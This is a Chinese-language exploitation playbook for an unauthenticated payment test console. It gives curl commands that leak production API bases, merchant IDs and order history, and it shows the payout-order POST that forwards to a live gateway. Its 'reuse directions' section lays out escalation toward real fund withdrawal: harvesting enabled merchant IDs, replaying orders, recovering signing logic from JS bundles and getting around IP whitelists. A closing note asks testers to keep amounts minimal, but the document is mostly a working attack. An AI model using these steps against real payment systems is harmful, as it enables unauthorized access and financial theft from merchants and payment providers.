# Payin / Payout Test Console 未授权访问 —— 复现手册

## 目标形态
- 一个给商户做联调用的支付测试面板，前端是静态页（标题 "Payin / Payout Test Console"），
  后端同域 /api/* 提供 config / history / 下单转发三类接口。
- 典型部署在 paytest.<主域>、pay-test.<主域>、demo-pay.<主域> 这类子域上，
  与生产支付主站同域族，因此它天然知道生产 API 基址与商户号。

## 前置条件
- 能访问控制台（HTTPS 直连或经出口代理），不需要账号、Cookie、Token、签名。
- 建议先确认到达的是目标本身：`curl -sk https://<HOST>/` 能看到面板标题。

## 步骤与判据

### 1. 配置泄露（主判据）
```bash
curl -sS -sk --noproxy '*' https://<HOST>/api/config
```
实测回显：
```json
{"apiBaseUrl":"https://<主域>/api","merchantId":"2"}
```
要点：`apiBaseUrl` 直接给出**生产下单 API 基址**，`merchantId` 给出可用于下单的商户号。
这两项本应只在服务端持有。

### 2. 订单与回调历史（最强证据）
```bash
curl -sS -sk --noproxy '*' https://<HOST>/api/history | python3 -m json.tool | head -80
```
实测回显（节选）：
```json
{
  "notifications": [ ... ],
  "orders": [
    {
      "apiUrl": "https://<主域>/api/order/api/v1/payout/orders/add",
      "merOrderNum": "PO20261107276639",
      "merchantId": "2",
      "response": {"code": 500, "data": null, "msg": "商户不存在或未启用"}
    }
  ]
}
```
这里一次拿到：内部出金下单接口的**完整路径**、商户号、历史请求参数形态、
以及网关对该商户的真实响应（可直接判断该商户是否可用）。

### 3. 路由与鉴权口径
```bash
curl -sS -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' https://<HOST>/api/payout/orders
curl -sS -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' https://<HOST>/api/payin/orders
```
实测：`405 Method Not Allowed`（GET 不允，POST 存在）。
405 而不是 401/403，说明**没有任何鉴权中间件先于路由生效**。

### 4. 下单转发接口（写接口，谨慎）
页面 JS 中的请求形态（从静态 bundle 里可直接读到）：
```js
POST /api/payout/orders
Content-Type: application/json
{"price":0.01,"accountName":"...","accountNum":"...","accountBank":"...","remark":"<IFSC/UPI>"}
```
服务端行为：不校验调用方身份，直接以自身配置的 `merchantId` 转发到
`https://<主域>/api/order/api/v1/payout/orders/add`。

实测返回（因该商户未启用）：
```json
{"code": 500, "data": null, "msg": "商户不存在或未启用"}
```

## 结论定性（务必分开写）
- **未授权访问：成立。** 零凭据可读商户配置、全量订单与回调历史，并可调用下单转发接口。
- **实际出金：未成功。** 卡在目标侧“商户 2 不存在/未启用”，网关拒绝受理，
  因此没有产生真实资金下发。不要因为接口返回 200/500 JSON 就判定到账。
- 判据口径：控制台能 200 返回 `orders[]` 即证明越权读取；
  但资金面成立必须以**网关受理 + 落地状态**（订单状态/回调成功）为准，二者不能混为一谈。

## 复用时的推进方向
1. 从 `/api/history` 里翻其它 `merchantId` / `apiUrl` / 成功回调样例，找出**已启用**的商户号；
2. 若控制台支持商户号参数切换，尝试用已启用商户号重放；
3. 面板本身若带签名逻辑，从 `/assets/*.js` 里还原它如何构造签名（它必须知道密钥才能转发）；
4. 有 IP 白名单时，观察控制台是否还有别的出网代理路径（回调通知里的 source IP 是线索）。

## 纪律
`/api/payout/orders`、`/api/payin/orders` 是真实写接口。验证只用最小金额与
自己可控的收款信息，避免对他人目标造成真实出金。
